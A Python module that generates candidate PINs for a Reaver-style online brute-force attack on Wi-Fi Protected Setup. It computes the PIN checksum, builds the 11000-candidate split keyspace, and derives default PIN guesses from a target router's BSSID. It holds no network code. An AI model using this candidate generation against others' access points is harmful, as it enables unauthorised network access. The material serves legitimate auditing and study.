"""WPS PIN keyspace: checksum, the 11000-entry split, and default-PIN seeds.

An 8-digit WPS PIN is 7 digits + a checksum digit. The online brute force
splits the keyspace Reaver-style: the first 4 digits (10^4 = 10000
candidates) are confirmed via M4/NACK, then the next 3 digits plus the
forced checksum (10^3 = 1000 candidates) via M6/NACK — 11000 attempts worst
case instead of 10^7.
"""

from __future__ import annotations


def pin_checksum(pin7: str) -> str:
    """Return the WPS checksum digit for a 7-digit PIN prefix."""
    digits = [int(c) for c in pin7]
    total = 0
    for i, d in enumerate(digits):
        total += d * (3 if i % 2 == 0 else 1)
    return str((10 - (total % 10)) % 10)


def validate_pin(pin: str) -> bool:
    """True if *pin* is a valid 8-digit WPS PIN (digits + correct checksum)."""
    if len(pin) != 8 or not pin.isdigit():
        return False
    return pin[7] == pin_checksum(pin[:7])


def first_half_candidates() -> list[str]:
    """All 10000 first-half candidates, "0000".."9999"."""
    return [f"{i:04d}" for i in range(10000)]


def second_half_candidates(first_half: str) -> list[str]:
    """All 1000 full 8-digit PINs for a confirmed *first_half*.

    Each is first_half + 3 digits + the forced checksum digit.
    """
    out: list[str] = []
    for i in range(1000):
        seven = f"{first_half}{i:03d}"
        out.append(seven + pin_checksum(seven))
    return out


def default_pins(bssid: str) -> list[str]:
    """Checksum-valid default/derived PIN candidates for a target BSSID.

    Common constants plus simple BSSID-derived guesses (some vendors derive
    the PIN from the MAC). De-duplicated, order preserved, invalid dropped.
    """
    bssid_bytes = bytes.fromhex(bssid.replace(":", ""))
    candidates: list[str] = ["12345670", "00000000"]

    mac_int = int.from_bytes(bssid_bytes[3:], "big")
    for offset in (0, 1, 2, 0x10000):
        base = f"{(mac_int + offset) % 10_000_000:07d}"
        candidates.append(base + pin_checksum(base))

    seen: set[str] = set()
    result: list[str] = []
    for pin in candidates:
        if pin not in seen and validate_pin(pin):
            seen.add(pin)
            result.append(pin)
    return result
